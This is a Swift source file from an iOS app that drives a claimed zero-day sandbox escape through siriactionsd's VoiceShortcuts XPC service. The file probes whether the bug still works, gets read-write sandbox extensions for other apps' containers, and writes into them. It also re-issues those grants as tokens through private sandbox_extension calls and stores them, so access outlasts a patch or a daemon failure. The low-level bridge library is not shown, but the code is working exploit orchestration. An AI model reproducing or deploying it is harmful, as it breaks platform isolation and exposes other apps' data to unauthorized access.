import Darwin
import Foundation
import Hotd0g

/// Hotd0g直刷's escape: the hotd0g chain, driven from inside this app.
///
/// ## What it is
///
/// `siriactionsd` vends `com.apple.siri.VoiceShortcuts.xpc` and exports
/// `-resolveBookmarkData:completion:` **without** the `VCAccessSpecifier` check
/// every sibling method performs, and it resolves the FileProvider identifier
/// without verifying its blob. Point that at `PhotosFileProvider` with an item
/// that climbs out of the provider's own tree and the daemon hands back a
/// wrapper whose scope covers the real path — including paths this process
/// cannot `lstat`, which is exactly what a container we have never touched
/// looks like.
///
/// The published range started at iOS 15.0 and stopped at 27.3 (RC); the
/// gate itself only enforces the floor (17.0) — 27.3 正式版 still resolves.
/// The bridge (`Hotd0g`) does the
/// XPC round trip and the bookmark rebuild; this type owns the policy:
///
///  * a version gate, so an obviously-patched system is refused before any
///    attempt;
///  * a cached **runtime probe** — connect, then one real grant on the
///    containers root — because a version number cannot prove a hotd0g is still
///    there (a Rapid Security Response patches the component and leaves the
///    version alone);
///  * the error wording, so a failed handshake reads as the layer that failed
///    instead of "刷入失败".
///
/// ## What it is not
///
/// It is not a jailbreak and it adds no entitlement: the escape runs as
/// `mobile`, exactly as this app does, and every write still goes through the
/// same store layout and the same activation step as 本机直刷. It is also not
/// stable — a hotd0g is a countdown — which is why nothing caches "available"
/// across a failure and why the channel re-probes immediately before writing.
enum ZeroDayEscape {
    /// The mach service the chain talks to.
    static let serviceName = "com.apple.siri.VoiceShortcuts.xpc"

    /// The bridge's own name for the chain, for log lines.
    static let chainName = "hotd0g"

    /// Posted (on the main queue) whenever a probe finishes, so the views that
    /// show its verdict can re-render without polling `lastReport`.
    static let probeDidFinishNotification = Notification.Name("DriftZeroDayProbeDidFinish")

    /// The floor the chain was published for. There is no ceiling: the
    /// exploit kept working on iOS 27.3 正式版 (2026-12-15), so the gate only
    /// checks the lower bound and the runtime probe decides the rest.
    static let floorVersion = "17.0"

    // MARK: - Reports

    /// What one probe found, in the words a log reader needs.
    struct Report: Sendable {
        let ok: Bool
        /// `connect` / `carrier` / `forge` / `resolve` / `consume` / `done`.
        let stage: String
        let detail: String
        let tokenClass: String
        let entries: Int
        let milliseconds: Double
        let date: Date
        /// Which connection recipe worked (0 = default + system protocol), and
        /// the reply arity it settled on. Nil when the probe never got that far.
        var strategy: Int? = nil
        var arity: Int? = nil

        var summary: String {
            let state = ok ? "可用" : "不可用（\(stage)）"
            var text = "\(state) · 令牌 \(tokenClass)"
            if let strategy { text += " · s\(strategy)/arity\(arity ?? -1)" }
            return text + String(format: " · %.0f ms", milliseconds)
        }
    }

    /// How this build was signed, as the bridge reads it.
    ///
    /// The decisive field is `matchesBundle`: a re-signed build whose bundle id
    /// is not the certificate's App ID carries an `application-identifier` that
    /// points somewhere else, and that is enough for a system service to refuse
    /// the connection before any bookmark is even mentioned.
    struct Signing: Sendable {
        let bundleID: String
        let appIdentifier: String
        let team: String
        let siri: String
        let profilePresent: Bool
        let profileHasSiri: Bool
        let matchesBundle: Bool
        let summary: String
    }

    static func signing() -> Signing {
        let raw = hd_signing()
        func text(_ key: String) -> String { (raw[key] as? String) ?? "" }
        func flag(_ key: String) -> Bool { (raw[key] as? NSNumber)?.boolValue ?? false }
        return Signing(bundleID: text("bundleIdentifier"),
                       appIdentifier: text("applicationIdentifier"),
                       team: text("teamIdentifier"),
                       siri: text("siriEntitlement"),
                       profilePresent: flag("profilePresent"),
                       profileHasSiri: flag("profileHasSiri"),
                       matchesBundle: flag("matchesBundle"),
                       summary: text("summary"))
    }

    enum Failure: LocalizedError {
        /// The running system is outside the published range.
        case unsupportedSystem(String)
        /// The probe never passed — the chain is gone, or the daemon refused.
        case probeFailed(Report)
        /// One grant failed, with the bridge's own stage and message.
        case refused(stage: String, message: String)

        var errorDescription: String? {
            switch self {
            case .unsupportedSystem(let version):
                return "Hotd0g直刷从 iOS \(floorVersion) 起可用（不设上限）；这台设备报告的是 "
                    + (version.isEmpty ? "未知系统" : "iOS \(version)") + "。"
                    + "这条链是公开的 0day，哪天被系统补掉，探测就会失败——以界面上的探测结论为准。"
            case .probeFailed(let report):
                let hint: String
                if report.detail.contains("no pid") {
                    // launchd answered the name but no process appeared. The
                    // usual cause is throttling from repeated spawns, not a
                    // closed channel — say so, because "this build cannot do it"
                    // was wrong the last time it was printed here.
                    hint = "服务进程这次没有起来（pid 0）：名字在、查询也被允许，但 launchd 没拉起它。"
                        + "通常是短时间内反复探测被系统节流——等几十秒再选中这个方式会重探一次，"
                        + "大多数情况下就恢复了；如果一直如此，才可能是这个构建上这条路被关掉。"
                } else if report.detail.contains("registered") {
                    hint = "服务名在、系统也允许查询（可达性 registered），但连接被断开。"
                        + "先等一会儿重试；持续如此再考虑这个构建是否已经关掉这条路。"
                } else {
                    hint = "这条通道依赖 VoiceShortcuts 的越权解析；探测失败就不会再往下写，"
                        + "也不会自动改走别的通道。"
                }
                return "Hotd0g直刷的运行时探测没通过（\(report.stage)）：\(report.detail)。\(hint)"
            case .refused(let stage, let message):
                return "Hotd0g直刷授权失败（\(stage)）：\(message)"
            }
        }
    }

    // MARK: - State

    private static let lock = NSLock()
    /// Serializes probes. A selection probe and a run's own probe can overlap
    /// (the user picks the row and taps 刷入 straight away), and the bridge keeps
    /// one connection and one "disconnect on failure" flag — two probes at once
    /// would tear down each other's socket mid-handshake.
    private static let probeLock = NSLock()
    private static var cachedReport: Report?
    /// When the chain last proved itself (probe or grant). A failure right
    /// after a flash/delete is usually launchd throttling the on-demand
    /// service, not the channel dying — Grace's field report (2026-12-13):
    /// status flipped 可用→不可用 after successful operations. Within this
    /// window a failure is logged and recovery is scheduled, but the
    /// displayed verdict stays 可用.
    private static var lastOkDate: Date?
    private static let stickyOkWindow: TimeInterval = 300
    private static var loggerInstalled = false
    /// True while a selection-triggered probe is running, so the method row can
    /// say 探测中 instead of showing the previous verdict as if it were current.
    private static var probing = false

    /// The last probe this process ran, if any.
    static var lastReport: Report? {
        lock.lock()
        defer { lock.unlock() }
        return cachedReport
    }

    // MARK: - Version gate

    static var processVersion: String { WorseQueryEscape.processVersion }
    static var processBuildVersion: String { WorseQueryEscape.processBuildVersion }

    /// Whether the running system is at or above the floor.
    ///
    /// Only a lower bound: the public write-up stopped at 27.3, but the chain
    /// still worked on 27.3 正式版, so an upper bound would refuse the build a
    /// user has already verified. Whether it works is answered by the probe.
    static func isSupported(version: String) -> Bool {
        guard let low = PosterBoard.compareVersion(version, floorVersion) else {
            return false
        }
        return low >= 0
    }

    static var isSupportedOnThisDevice: Bool {
        isSupported(version: processVersion)
    }

    /// Whether a run may use this route right now.
    ///
    /// Optimistic before the first probe (the range says it should work, and
    /// the engine probes before it writes), pessimistic after a failure: one
    /// refused handshake is enough to stand the channel down until the next
    /// explicit probe.
    static var isAvailable: Bool {
        guard isSupportedOnThisDevice else { return false }
        if let report = lastReport { return report.ok }
        // Nothing probed yet in this process: the row says 选中后探测 and the
        // probe runs when the channel is picked. Reading it as available here is
        // what lets a manual pick reach that probe at all — an unprobed "no"
        // would block the one action that can produce a real answer.
        return true
    }

    /// Why the route is unavailable, or `""` when it is available. One wording
    /// for the judgement card, the engine's check and the row's disabled state.
    static var unavailableReason: String {
        if !isSupportedOnThisDevice {
            return "Hotd0g直刷从 iOS \(floorVersion) 起可用（不设上限），"
                + "这台设备报告的是 iOS \(processVersion)。"
        }
        if let report = lastReport, !report.ok {
            return "Hotd0g直刷的探测没通过（\(report.stage)）：\(report.detail)"
        }
        return ""
    }

    /// Whether a probe is running right now.
    static var isProbing: Bool {
        lock.lock()
        defer { lock.unlock() }
        return probing
    }

    /// Run a real probe because the user just picked the channel.
    ///
    /// This is the channel's only automatic probe: it is not run at launch (a
    /// dead chain would spend XPC waits on every cold start for an answer that
    /// cannot change) and it is not run by the read-only status blocks. The
    /// row says 选中后探测 until this returns, then says what it measured.
    /// Blocks on the XPC round trips, so call it off the main thread.
    static func probeOnSelection(log: @escaping (String) -> Void) async {
        lock.lock()
        let already = probing
        lock.unlock()
        guard !already else { return }
        await withCheckedContinuation { continuation in
            DispatchQueue.global(qos: .userInitiated).async {
                _ = probe(force: true) { line in log(line) }
                continuation.resume()
            }
        }
    }

    /// How long a successful probe is trusted for a *forced* probe (picking the
    /// row, starting a run). The connection is warm and the answer cannot have
    /// changed; reconnecting here only adds spawn pressure on the daemon.
    private static let recentSuccessWindow: TimeInterval = 10
    /// How long a failed probe is left alone before a forced probe retries it.
    /// launchd throttles a job that is spawned repeatedly, so retrying a refusal
    /// immediately makes the refusal last longer.
    private static let recentFailureWindow: TimeInterval = 30

    // MARK: - Recovery

    /// One automatic retry after a failed probe.
    ///
    /// A refusal is usually the daemon not being up yet (launchd starts it on
    /// demand and throttles a job that keeps being spawned), so the useful
    /// action is to wait — not to ask again immediately, and not to make the
    /// user remember to come back. The retry lands just past the failure window
    /// and updates the row through the usual notification. At most two rounds
    /// per process: after that the channel is genuinely unavailable and further
    /// attempts only add spawn pressure.
    private static let recoveryDelay: TimeInterval = 32
    private static let recoveryRounds = 2
    private static var recoveryScheduled = false
    private static var recoveryAttempts = 0

    private static func scheduleRecoveryIfNeeded(log: ((String) -> Void)?) {
        lock.lock()
        let already = recoveryScheduled || recoveryAttempts >= recoveryRounds
        if !already {
            recoveryScheduled = true
            recoveryAttempts += 1
        }
        lock.unlock()
        guard !already else { return }

        DispatchQueue.global(qos: .utility).asyncAfter(deadline: .now() + recoveryDelay) {
            lock.lock()
            recoveryScheduled = false
            let passed = cachedReport?.ok ?? false
            lock.unlock()
            guard !passed else { return }
            let line = "Hotd0g 探测：失败后自动重试一次（第 \(recoveryAttempts) 轮）"
            log?(line)
            AppLog.write(line)
            _ = probe(force: true) { message in log?(message) }
        }
    }

    // MARK: - Probe

    /// Connect, then do one real grant on the containers root.
    ///
    /// The grant is the point: a connect that answers only proves the daemon is
    /// up, while a scope for a path this process could not open proves the
    /// chain still works. The result is cached; `force` re-runs it.
    @discardableResult
    static func probe(force: Bool = false, log: ((String) -> Void)? = nil) -> Report {
        probeLock.lock()
        defer { probeLock.unlock() }
        lock.lock()
        if let cached = cachedReport {
            if !force {
                lock.unlock()
                return cached
            }
            // A forced probe is "ask again", not "ask constantly". The service
            // is started on demand and launchd throttles a job that keeps being
            // spawned, so a fresh success is reused and a fresh failure is left
            // alone until it can have changed.
            let age = Date().timeIntervalSince(cached.date)
            let window = cached.ok ? recentSuccessWindow : recentFailureWindow
            if age < window {
                lock.unlock()
                let line = "Hotd0g 探测：沿用 \(Int(age)) 秒前的结论（\(cached.ok ? "可用" : "不可用")）"
                log?(line)
                AppLog.write(line)
                return cached
            }
        }
        lock.unlock()

        installLoggerIfNeeded()
        lock.lock()
        probing = true
        lock.unlock()
        defer {
            lock.lock()
            probing = false
            lock.unlock()
            // Every finished probe — launch, selection, run — tells the views,
            // so a row drawn while it was running cannot keep the old verdict.
            DispatchQueue.main.async {
                NotificationCenter.default.post(name: probeDidFinishNotification, object: nil)
            }
        }
        if force {
            // A forced probe means "ask again for real": a reused corpse would
            // answer with the previous failure and prove nothing.
            disconnect()
        }
        let started = Date()
        let raw = hd_probe()
        let ok = (raw["ok"] as? NSNumber)?.boolValue ?? false
        let stage = (raw["stage"] as? String) ?? "connect"
        let tokenClass = (raw["tokenClass"] as? String) ?? "none"
        let entries = (raw["entries"] as? NSNumber)?.intValue ?? -1
        let milliseconds = (raw["ms"] as? NSNumber)?.doubleValue
            ?? Date().timeIntervalSince(started) * 1000
        var detail = (raw["error"] as? String)
            ?? (raw["control"] as? String)
            ?? (ok ? "VoiceShortcuts 握手与容器授权都通过" : "没有回应")
        var extra: [String: String] = ["stage": stage, "token": tokenClass,
                                       "entries": String(entries)]
        // The bridge reports one string per attempt (`s0/r1:dropped`, `s1/r1:ok`,
        // …): which strategy, which retry, and how it ended. That is the shape a
        // reader needs — the old per-attempt dictionaries described a ladder the
        // bridge no longer walks.
        if let lines = raw["attempts"] as? [String], !lines.isEmpty {
            extra["attempts"] = lines.joined(separator: " ")
        }
        if let strategy = (raw["strategy"] as? NSNumber)?.intValue {
            extra["strategy"] = String(strategy)
        }
        if let arity = (raw["replyArity"] as? NSNumber)?.intValue {
            extra["replyArity"] = String(arity)
        }
        if let path = raw["resolvedPath"] as? String, !path.isEmpty {
            extra["resolved"] = path
        }
        // Recorded, not judged: the field run on 3.5.2(11) used a build whose
        // bundle id differs from its certificate's app id and worked, so this is
        // context for a future report, never a precondition.
        extra["signing"] = ZeroDayEscape.signing().summary
        if !ok {
            // The one fact a 4097 withholds: did launchd refuse the lookup, or
            // was the socket handed over and the failure is above it? Recorded
            // with the failure so the next log package answers it.
            let rows = reachability()
            if !rows.isEmpty {
                let text = rows.map { row in
                    row.raw.isEmpty
                        ? "\(row.name)=\(row.state)"
                        : "\(row.name)=\(row.state)（裸连接 \(row.raw)）"
                }.joined(separator: " ")
                extra["reachability"] = text
                detail += "；可达性：\(text)"
            }
            // A dead connection must not be reused by the next attempt.
            disconnect()
        }

        var report = Report(ok: ok, stage: stage, detail: detail, tokenClass: tokenClass,
                            entries: entries, milliseconds: milliseconds, date: Date())
        report.strategy = (raw["strategy"] as? NSNumber)?.intValue
        report.arity = (raw["replyArity"] as? NSNumber)?.intValue
        lock.lock()
        if ok {
            lastOkDate = report.date
            cachedReport = report
        } else if let lastOk = lastOkDate,
                  report.date.timeIntervalSince(lastOk) < stickyOkWindow,
                  cachedReport?.ok == true {
            // Keep the 可用 verdict; the failure still logs below and the
            // recovery probe re-checks once the throttle lifts.
        } else {
            cachedReport = report
        }
        lock.unlock()

        if !ok { scheduleRecoveryIfNeeded(log: log) }
        let line = "Hotd0g 探测：\(report.summary)"
        log?(line)
        AppLog.write(line)
        ChannelJournal.shared.record(channel: "Hotd0g直刷", step: "probe",
                                     path: "/private/var/mobile/Containers",
                                     detail: detail,
                                     milliseconds: milliseconds,
                                     extra: extra)
        return report
    }

    /// Drop the bridge's XPC connection so the next attempt builds a new one.
    ///
    /// A connection the system already tore down still answers "cached" to the
    /// bridge's reuse check, and every later call then reports the same 4097
    /// without ever reaching the daemon. Both the failure path here and the
    /// failure path of a run call this.
    static func disconnect() {
        hd_disconnect()
    }

    private static var cachedReachability: [(name: String, state: String, raw: String)]?

    /// Whether launchd lets this process reach the service at all, per name.
    ///
    /// A 4097 cannot say *where* the failure is; this can. Read-only, no state
    /// change, and cached for the process: the lookup itself is one warp call
    /// per name, but the answer cannot change while the app runs.
    static func reachability() -> [(name: String, state: String, raw: String)] {
        lock.lock()
        if let cached = cachedReachability {
            lock.unlock()
            return cached
        }
        lock.unlock()

        let raw = hd_reachability()
        let rows = (raw["services"] as? [[String: Any]]) ?? []
        let parsed: [(name: String, state: String, raw: String)] = rows.compactMap { row in
            guard let name = row["name"] as? String,
                  let state = row["state"] as? String else { return nil }
            return (name, state, (row["raw"] as? String) ?? "")
        }
        lock.lock()
        if !parsed.isEmpty { cachedReachability = parsed }
        lock.unlock()
        return parsed
    }

    /// Throw the cached verdict away, so the next read asks again instead of
    /// repeating a stale answer. `probe(force: true)` re-runs the whole thing
    /// and is what the channel uses at the head of every apply; this is for a
    /// caller that wants the *next* availability read to be a fresh attempt.
    static func invalidate() {
        lock.lock()
        cachedReport = nil
        lock.unlock()
    }

    // MARK: - Extensions

    /// Consume a read-write extension for `path` and return its handle.
    ///
    /// - Parameters:
    ///   - path: an absolute canonical path (`/private/var/…`). The traversal
    ///     route is computed from it, so a `/var/…` spelling is normalised by
    ///     the bridge.
    ///   - createDirectory: accepted for parity with `WorseQueryEscape`; the
    ///     chain issues one extension per path and does not care whether the
    ///     directory exists yet.
    static func consume(path: String, createDirectory: Bool = false) throws -> Int64 {
        guard isSupportedOnThisDevice else {
            throw Failure.unsupportedSystem(processVersion)
        }
        // A cached failed probe is advice for the UI, not a lock: the ladder
        // rebuilds the connection and may well succeed (the run that first
        // worked on 27.2 started from a failed probe). Refusing here turned one
        // stale verdict into a cascade of "probe failed" errors.
        installLoggerIfNeeded()

        // A token from an earlier grant is tried first. It costs one syscall and
        // it is the difference between "the service is down so nothing works"
        // and "the service is down so new paths wait, old ones do not".
        if let stored = SandboxTokenStore.restore(path: path) {
            AppLog.write("Hotd0g：复用已存令牌 path=\(path) → handle \(stored)")
            ChannelJournal.shared.record(channel: "Hotd0g直刷", step: "grant", path: path,
                                         detail: "复用已存令牌 handle \(stored)",
                                         milliseconds: 0,
                                         extra: ["route": "stored-token"])
            return stored
        }

        let started = Date()
        let raw = hd_grant(path)
        let handle = (raw["handle"] as? NSNumber)?.int64Value ?? -1
        let stage = (raw["stage"] as? String) ?? "grant"
        let route = (raw["route"] as? String) ?? ""
        let tokenClass = (raw["tokenClass"] as? String) ?? "none"
        let resolved = (raw["resolvedPath"] as? String) ?? ""
        let willCreate = createDirectory
        let milliseconds = Date().timeIntervalSince(started) * 1000

        guard (raw["ok"] as? NSNumber)?.boolValue ?? false, handle > 0 else {
            let message = (raw["error"] as? String) ?? "没有拿到扩展句柄"
            ChannelJournal.shared.record(channel: "Hotd0g直刷", step: "grant",
                                         path: path,
                                         detail: "\(stage)：\(message)",
                                         milliseconds: milliseconds,
                                         extra: ["route": route, "resolved": resolved,
                                                 "createDirectory": String(willCreate)])
            // A refused grant is stored, not erased. Erasing it would make the
            // next `isAvailable` read "unknown" and answer 可用 again — the
            // opposite of standing the channel down — and the settings block
            // would forget the refusal it just showed. A genuine retry goes
            // through `probe(force: true)`, which the channel runs at the head
            // of every apply anyway.
            lock.lock()
            if !(cachedReport?.ok == true
                 && lastOkDate.map({ Date().timeIntervalSince($0) < stickyOkWindow }) == true) {
                cachedReport = Report(ok: false, stage: stage, detail: message,
                                      tokenClass: "none", entries: -1,
                                      milliseconds: milliseconds, date: Date())
            }
            lock.unlock()
            // A grant that failed at the transport level leaves a connection
            // that will never answer again; drop it so the next run's probe
            // starts from a fresh socket.
            if stage == "connect" || stage == "resolve" {
                disconnect()
            }
            throw Failure.refused(stage: stage, message: message)
        }

        ChannelJournal.shared.record(channel: "Hotd0g直刷", step: "grant",
                                     path: path,
                                     detail: "handle \(handle) · \(tokenClass) · \(route)",
                                     milliseconds: milliseconds,
                                     extra: ["resolved": resolved,
                                             "entries": String((raw["entries"] as? NSNumber)?.intValue ?? -1),
                                             "createDirectory": String(willCreate)])
        // A successful grant is the strongest evidence the chain works *right
        // now*: it is the same daemon, the same ladder and the same folder the
        // run is about to write into. Record it as the current verdict, or one
        // failed attempt earlier in this run leaves the row reading 不可用 after a
        // successful flash — the exact inversion the field report found.
        let entryCount = (raw["entries"] as? NSNumber)?.intValue ?? -1
        lock.lock()
        lastOkDate = Date()
        cachedReport = Report(ok: true, stage: "grant",
                              detail: "handle \(handle) · \(tokenClass) · \(route)",
                              tokenClass: tokenClass, entries: entryCount,
                              milliseconds: milliseconds, date: Date())
        lock.unlock()
        DispatchQueue.main.async {
            NotificationCenter.default.post(name: probeDidFinishNotification, object: nil)
        }
        // Store what the daemon just granted, while this process still holds it:
        // a later launch can then reach the same path even if `siriactionsd` has
        // stopped answering by then.
        let stored = SandboxTokenStore.remember(path: path)
        AppLog.write("Hotd0g：consume path=\(path) route=\(route) → handle \(handle)"
                     + (stored ? " · 已存令牌" : " · 未能存令牌"))
        return handle
    }

    /// Release a handle `consume` returned.
    static func release(_ handle: Int64) {
        guard handle > 0 else { return }
        _ = hd_release(handle)
    }

    // MARK: - Bridge plumbing

    /// Route the bridge's own lines into the app log, once per process. The
    /// bridge is silent otherwise, which would make a failed handshake
    /// indistinguishable from a failed write.
    private static func installLoggerIfNeeded() {
        lock.lock()
        let already = loggerInstalled
        loggerInstalled = true
        lock.unlock()
        guard !already else { return }
        hd_set_logger { line in
            AppLog.write("[0day] \(line)")
        }
    }

    // MARK: - Inode → path

    /// The real path of an inode on the volume `volume` is on, or `nil`.
    ///
    /// `fsgetpath` is what makes a `fid=<inode>` line in a log readable: the
    /// escape reports targets by inode, and a diagnostic that says "unknown
    /// file" is worth nothing. Read-only and best effort — a refusal is not an
    /// error anywhere in the app.
    static func path(forInode inode: UInt64, volume: String = "/private/var/mobile") -> String? {
        guard inode > 0 else { return nil }
        return hd_path_for_inode(volume, inode)
    }
}

// MARK: - Extensions that outlive the daemon

/// A sandbox extension kept as a **token string**, so a grant that already
/// happened survives the daemon that granted it.
///
/// ## Why
///
/// The chain hands back an extension for one path and the app consumes it into
/// a handle that dies with the process. Everything the app can reach is
/// therefore only as available as `siriactionsd` is *right now*: when the
/// service stops answering — it is started on demand, and on some builds it
/// comes up and dies immediately — every container the app could already read
/// becomes unreadable again, and the app has nothing to show but a failure.
///
/// A consumed extension can be re-issued as a token by the process that holds
/// it (`sandbox_extension_issue_file`), and a token can be consumed again in a
/// later launch. So: the moment a grant succeeds, this stores one. From then on
/// the app tries the stored token first and only asks the daemon when there is
/// nothing stored, or what is stored has been revoked.
///
/// ## What it is not
///
/// It cannot conjure a grant. `sandbox_extension_issue_file` only re-issues
/// what the caller already holds, so a path this process has never been granted
/// still needs the chain. Nothing here makes the escape itself more reliable —
/// it stops the *already granted* half from being taken away by a service that
/// fell over.
enum SandboxTokenStore {
    /// Token class for read-write access to a file path. The read-only variant
    /// would be enough for reading, but the app's whole job is writing.
    private static let tokenClass = "com.apple.app-sandbox.read-write"

    /// How many paths to keep. A container scan touches every app's folder, and
    /// a dictionary without a ceiling would grow with the device; the most
    /// recently granted paths are the ones a relaunch asks for first.
    private static let maximumEntries = 48

    private static let defaultsKey = "Drift.sandboxTokens"

    private typealias IssueFn = @convention(c) (UnsafePointer<CChar>, UnsafePointer<CChar>,
                                                UInt32) -> UnsafeMutablePointer<CChar>?
    private typealias ConsumeFn = @convention(c) (UnsafePointer<CChar>) -> Int64
    private typealias ReleaseFn = @convention(c) (Int64) -> Int32

    // Resolved on each use rather than in a stored property: `dlopen`/`dlsym`
    // are cheap after the first call, and a stored property cannot call another
    // static member while the type is still being initialised.
    private static var issue: IssueFn? { symbol("sandbox_extension_issue_file") }
    private static var consume: ConsumeFn? { symbol("sandbox_extension_consume") }
    private static var release: ReleaseFn? { symbol("sandbox_extension_release") }

    private static func symbol<T>(_ name: String) -> T? {
        guard let handle = dlopen("/usr/lib/system/libsystem_sandbox.dylib", RTLD_NOW),
              let pointer = dlsym(handle, name) else { return nil }
        return unsafeBitCast(pointer, to: T.self)
    }

    /// True when the process can re-issue and consume tokens at all.
    static var isSupported: Bool { issue != nil && consume != nil }

    // MARK: Storage

    /// Path → token, oldest first. Rebuilt as an ordered list because Swift's
    /// dictionary has no order and the ceiling has to drop something.
    private static func load() -> [(path: String, token: String)] {
        guard let stored = UserDefaults.standard.array(forKey: defaultsKey) as? [[String: String]]
        else { return [] }
        return stored.compactMap { entry in
            guard let path = entry["path"], let token = entry["token"] else { return nil }
            return (path, token)
        }
    }

    private static func save(_ entries: [(path: String, token: String)]) {
        let trimmed = entries.count > maximumEntries
            ? Array(entries.suffix(maximumEntries)) : entries
        UserDefaults.standard.set(trimmed.map { ["path": $0.path, "token": $0.token] },
                                  forKey: defaultsKey)
    }

    // MARK: Use

    /// Re-issue whatever this process currently holds for `path` and store it.
    ///
    /// Must be called **after** a successful consume: the extension has to be
    /// live in this process for the issue to mean anything. Returns whether a
    /// token was stored; a `false` is not an error anywhere in the app.
    @discardableResult
    static func remember(path: String) -> Bool {
        guard let issue, isSupported else { return false }
        let issued: UnsafeMutablePointer<CChar>? = path.withCString { pathPointer in
            tokenClass.withCString { classPointer in
                issue(classPointer, pathPointer, 0)
            }
        }
        guard let issued else { return false }
        defer { free(issued) }
        let token = String(cString: issued)
        guard !token.isEmpty else { return false }

        var entries = load().filter { $0.path != path }
        entries.append((path, token))
        save(entries)
        return true
    }

    /// Consume a stored token for `path`. Returns a live handle, or nil when
    /// nothing is stored or what is stored no longer works — in which case the
    /// dead entry is dropped so the next check does not pay for it again.
    static func restore(path: String) -> Int64? {
        guard let consume else { return nil }
        guard let entry = load().last(where: { $0.path == path }) else { return nil }
        let handle = entry.token.withCString { consume($0) }
        guard handle > 0 else {
            forget(path: path)
            return nil
        }
        return handle
    }

    /// Whether a stored token would still be accepted, without keeping the
    /// handle it costs. Used by the availability row.
    static func isUsable(path: String) -> Bool {
        guard let consume else { return false }
        guard let entry = load().last(where: { $0.path == path }) else { return false }
        let handle = entry.token.withCString { consume($0) }
        guard handle > 0 else {
            forget(path: path)
            return false
        }
        _ = release?(handle)
        return true
    }

    static func forget(path: String) {
        let entries = load().filter { $0.path != path }
        save(entries)
    }

    /// How many paths currently carry a stored token.
    static var count: Int { load().count }

    static func forgetAll() {
        UserDefaults.standard.removeObject(forKey: defaultsKey)
    }
}
